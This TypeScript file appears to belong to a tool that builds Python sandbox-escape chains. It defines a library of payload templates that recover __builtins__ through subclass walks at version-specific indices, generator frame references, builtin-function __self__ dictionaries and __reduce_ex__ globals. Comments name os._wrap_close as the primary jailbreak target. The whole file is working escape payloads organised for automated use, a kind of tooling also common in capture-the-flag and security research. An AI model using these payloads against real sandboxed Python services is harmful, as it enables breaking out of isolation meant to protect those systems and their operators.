import type { Gadget } from '../types';

/**
 * Helper to create a standard subclass walk gadget.
 * Pattern: {base}.__subclasses__()[INDEX].__init__.__globals__['__builtins__']
 */
function makeSubclassWalkGadget(
  index: number,
  priority: number,
  minPython?: string,
  maxPython?: string,
  description?: string,
): Gadget {
  return {
    id: `builtins_subclass_${index}`,
    description: description ?? `subclass walk to index ${index}`,
    produces: 'builtins',
    requires: { base: 'class_obj' },
    template:
      `{base}.__subclasses__()[${index}].__init__.__globals__['__builtins__']`,
    priority,
    minPython,
    maxPython,
  };
}

// ---------------------------------------------------------------------------
// Subclass walk variants — indices span 61 through 230 across Python versions
// ---------------------------------------------------------------------------
// Common target classes by index range (CPython 3.x):
//   61-80   warnings.catch_warnings
//   96-120  FileLoader / IncrementalDecoder
//   127-170 os._wrap_close (most common pyjail target)
//   180-240 _sitebuiltins._Helper / _Printer
const subclassWalkVariants: Gadget[] = [
  // warnings.catch_warnings range
  makeSubclassWalkGadget(61, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 61'),
  makeSubclassWalkGadget(72, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 72'),
  makeSubclassWalkGadget(80, 4, undefined, undefined,
    'subclass walk via warnings.catch_warnings at index 80'),

  // Mid-range (FileLoader, IncrementalDecoder)
  makeSubclassWalkGadget(96, 4),
  makeSubclassWalkGadget(107, 4),
  makeSubclassWalkGadget(118, 4, undefined, undefined,
    'subclass walk via FileLoader.get_data at index 118'),

  // os._wrap_close range (primary jailbreak target)
  makeSubclassWalkGadget(128, 3, undefined, '3.7'),
  makeSubclassWalkGadget(133, 3),
  makeSubclassWalkGadget(138, 3, '3.7', '3.10'),
  makeSubclassWalkGadget(142, 3),
  makeSubclassWalkGadget(155, 3, '3.9', '3.10'),
  makeSubclassWalkGadget(158, 3, '3.10', undefined,
    'subclass walk to os._wrap_close at index 158 (Python 3.11)'),
  makeSubclassWalkGadget(160, 3, '3.11', undefined),

  // Upper range (_sitebuiltins, etc.)
  makeSubclassWalkGadget(170, 4),
  makeSubclassWalkGadget(195, 4),
  makeSubclassWalkGadget(220, 4),
];

// ---------------------------------------------------------------------------
// All builtins gadgets
// ---------------------------------------------------------------------------
export const builtinsGadgets: Gadget[] = [
  // === Self-contained (no dependencies) ===

  {
    id: 'builtins_gen_frame',
    description: '(a for a in ()).gi_frame.f_builtins — generator frame builtins',
    produces: 'builtins',
    requires: {},
    template: '(a for a in ()).gi_frame.f_builtins',
    priority: 0,
  },
  {
    id: 'builtins_gen_frame_back',
    description:
      '(a for a in ()).gi_frame.f_back.f_builtins — generator frame back reference',
    produces: 'builtins',
    requires: {},
    template: '(a for a in ()).gi_frame.f_back.f_builtins',
    priority: 4,
  },
  {
    id: 'builtins_id_self',
    description: 'id.__self__.__dict__ — builtins dict via id function',
    produces: 'builtins',
    requires: {},
    template: 'id.__self__.__dict__',
    priority: 0,
  },
  {
    id: 'builtins_print_self',
    description: 'print.__self__.__dict__ — builtins dict via print function',
    produces: 'builtins',
    requires: {},
    template: 'print.__self__.__dict__',
    priority: 1,
  },
  {
    id: 'builtins_len_self',
    description: 'len.__self__.__dict__ — builtins dict via len function',
    produces: 'builtins',
    requires: {},
    template: 'len.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_eval_self',
    description: 'eval.__self__.__dict__ — builtins dict via eval function',
    produces: 'builtins',
    requires: {},
    template: 'eval.__self__.__dict__',
    priority: 2,
  },
  {
    id: 'builtins_reduce_ex',
    description:
      '().__reduce_ex__(2)[0].__builtins__ — builtins via tuple reduce_ex',
    produces: 'builtins',
    requires: {},
    template: '().__reduce_ex__(2)[0].__builtins__',
    priority: 3,
  },
  {
    id: 'builtins_reduce_ex_globals',
    description:
      '().__reduce_ex__(2)[0].__init__.__globals__[\'__builtins__\']'
      + ' — builtins via reduce_ex init globals',
    produces: 'builtins',
    requires: {},
    template: '().__reduce_ex__(2)[0].__init__.__globals__[\'__builtins__\']',
    priority: 4,
  },

  // === Subclass walk (requires class_obj) ===
  ...subclassWalkVariants,

  // === type.__subclasses__ (requires type_obj) ===
  {
    id: 'builtins_type_subclasses',
    description:
      '{type}.__subclasses__({type})[0].register.__globals__[\'__builtins__\']'
      + ' — type subclass walk via register',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[0].register.__globals__['__builtins__']",
    priority: 5,
  },
  {
    id: 'builtins_type_subclasses_init',
    description:
      '{type}.__subclasses__({type})[0].__init__.__globals__[\'__builtins__\']'
      + ' — type subclass walk via __init__',
    produces: 'builtins',
    requires: { type: 'type_obj' },
    template:
      "{type}.__subclasses__({type})[0].__init__.__globals__['__builtins__']",
    priority: 6,
  },
];
